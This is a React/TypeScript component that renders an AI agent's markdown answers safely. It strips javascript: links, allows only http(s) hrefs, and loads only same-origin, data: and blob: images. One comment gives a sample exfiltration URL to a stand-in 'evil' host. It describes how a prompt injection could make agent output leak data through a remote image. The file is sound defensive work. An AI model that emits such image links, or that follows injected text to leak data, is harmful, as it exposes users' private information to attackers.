// Copyright 2026 Snowflake Inc.
// SPDX-License-Identifier: Apache-2.0
import { createContext, isValidElement, memo, useContext, useMemo } from 'react'
import ReactMarkdown, { defaultUrlTransform } from 'react-markdown'
import remarkGfm from 'remark-gfm'
import rehypeSanitize, { defaultSchema } from 'rehype-sanitize'
import type { Components } from 'react-markdown'
import { getHostAdapterOrNull } from '../../host/hostAdapter.js'

interface RenderContext {
  streaming: boolean
  /** Live-answer id: write-back fences may auto-apply. Absent everywhere else. */
  autoApplyScope?: string
  /** False renders every fenced block as code, never as a host extension (reasoning text). */
  extensions: boolean
}
const RenderContext = createContext<RenderContext>({ streaming: false, extensions: true })

const sanitizeSchema = {
  ...defaultSchema,
  protocols: {
    ...defaultSchema.protocols,
    // data:/blob: images stay inline; the img component below drops every other remote source.
    src: [...(defaultSchema.protocols?.src ?? []), 'data', 'blob'],
  },
  attributes: {
    ...defaultSchema.attributes,
    a: [['href', /^(?!javascript:)/i], 'title', 'target', 'rel'],
  },
}

function safeHref(href: string | undefined): string | undefined {
  if (!href) return undefined
  const trimmed = href.trim()
  if (/^https?:\/\//i.test(trimmed)) return trimmed
  return undefined
}

/**
 * Agent markdown may not make the browser fetch a remote image: `![](https://evil/?d=<data>)` is a
 * zero-click exfiltration channel for a prompt injection. Only data:image/, blob: and same-origin
 * images load; any other http(s) image becomes a link the user can choose to open.
 */
export function inlineImageSrc(src: string | undefined): string | undefined {
  if (!src) return undefined
  const trimmed = src.trim()
  if (/^data:image\//i.test(trimmed) || /^blob:/i.test(trimmed)) return trimmed
  if (typeof window === 'undefined') return undefined
  try {
    const url = new URL(trimmed, window.location.href)
    return url.origin === window.location.origin && /^https?:$/.test(url.protocol) ? url.href : undefined
  } catch {
    return undefined
  }
}

/** react-markdown's default drops data:/blob:; keep them for an image src only (ImageElement checks them again). */
function urlTransform(value: string, key: string): string {
  if (key === 'src' && /^(data:image\/|blob:)/i.test(value.trim())) return value
  return defaultUrlTransform(value)
}

function ImageElement({ src, alt, title }: React.ComponentProps<'img'>) {
  const raw = typeof src === 'string' ? src : undefined
  const inline = inlineImageSrc(raw)
  if (inline) return <img src={inline} alt={alt ?? ''} title={title} />
  const label = alt?.trim() || 'image'
  const href = safeHref(raw)
  if (!href) return <span className="md-image-blocked">[{label}]</span>
  return (
    <a className="md-image-link" href={href} target="_blank" rel="noopener noreferrer" title={href}>
      [image: {label}]
    </a>
  )
}

// A host message extension (e.g. Tableau `tableau-action`) replaces the whole fenced block,
// including the md-pre-wrap frame and its Copy button, which only make sense for real code.
function PreElement({ children }: React.ComponentProps<'pre'>) {
  const { streaming, autoApplyScope, extensions } = useContext(RenderContext)
  if (extensions && isValidElement<{ className?: string; children?: React.ReactNode }>(children)) {
    const lang = /language-([\w-]+)/.exec(children.props.className ?? '')?.[1]
    if (lang) {
      const text = extractText(children.props.children).replace(/\n$/, '')
      const ext = getHostAdapterOrNull()?.renderMessageExtension?.({ language: lang, text, streaming, ...(autoApplyScope ? { autoApplyScope } : {}) })
      if (ext) return <>{ext}</>
    }
  }
  return (
    <div className="md-pre-wrap">
      <pre>{children}</pre>
      <CopyCodeButton getCode={() => extractText(children)} />
    </div>
  )
}

const components: Components = {
  a({ href, children, ref: _ref, ...rest }) {
    const allowed = safeHref(href)
    if (!allowed) return <span>{children}</span>
    return (
      <a href={allowed} target="_blank" rel="noopener noreferrer" {...rest}>
        {children}
      </a>
    )
  },
  pre: PreElement,
  img: ImageElement,
}

interface Props {
  text: string
  streaming?: boolean
  /** Set only for an answer streamed live in this page session; see HostAdapter.renderMessageExtension. */
  autoApplyScope?: string
  /** Default true. False keeps host extensions (write-back chips) out of this text. */
  extensions?: boolean
}

function MarkdownMessageImpl({ text, streaming, autoApplyScope, extensions = true }: Props) {
  const ctx = useMemo<RenderContext>(
    () => ({ streaming: !!streaming, autoApplyScope, extensions }),
    [streaming, autoApplyScope, extensions],
  )
  return (
    <div className="md-message">
      <RenderContext.Provider value={ctx}>
      <ReactMarkdown
        remarkPlugins={[remarkGfm]}
        rehypePlugins={[[rehypeSanitize, sanitizeSchema]]}
        urlTransform={urlTransform}
        components={components}
      >
        {text}
      </ReactMarkdown>
      </RenderContext.Provider>
      {streaming && <span className="cursor">▌</span>}
    </div>
  )
}

/**
 * Memoized because a full remark/rehype parse of the answer is the single most expensive thing
 * in a streamed render. The parse itself can't be made incremental behind react-markdown's API,
 * so the lever is how often it runs: never for a finished turn whose text hasn't changed, and -
 * thanks to useAgentStream's per-frame delta coalescing - at most once a frame for the live one.
 */
export const MarkdownMessage = memo(MarkdownMessageImpl)

function CopyCodeButton({ getCode }: { getCode: () => string }) {
  async function handleCopy() {
    await navigator.clipboard.writeText(getCode()).catch(() => {})
  }
  return (
    <button className="copy-code-btn" onClick={handleCopy} title="Copy code">
      Copy
    </button>
  )
}

function extractText(node: React.ReactNode): string {
  if (typeof node === 'string') return node
  if (Array.isArray(node)) return node.map(extractText).join('')
  if (node && typeof node === 'object' && 'props' in (node as any)) {
    return extractText((node as any).props.children)
  }
  return ''
}
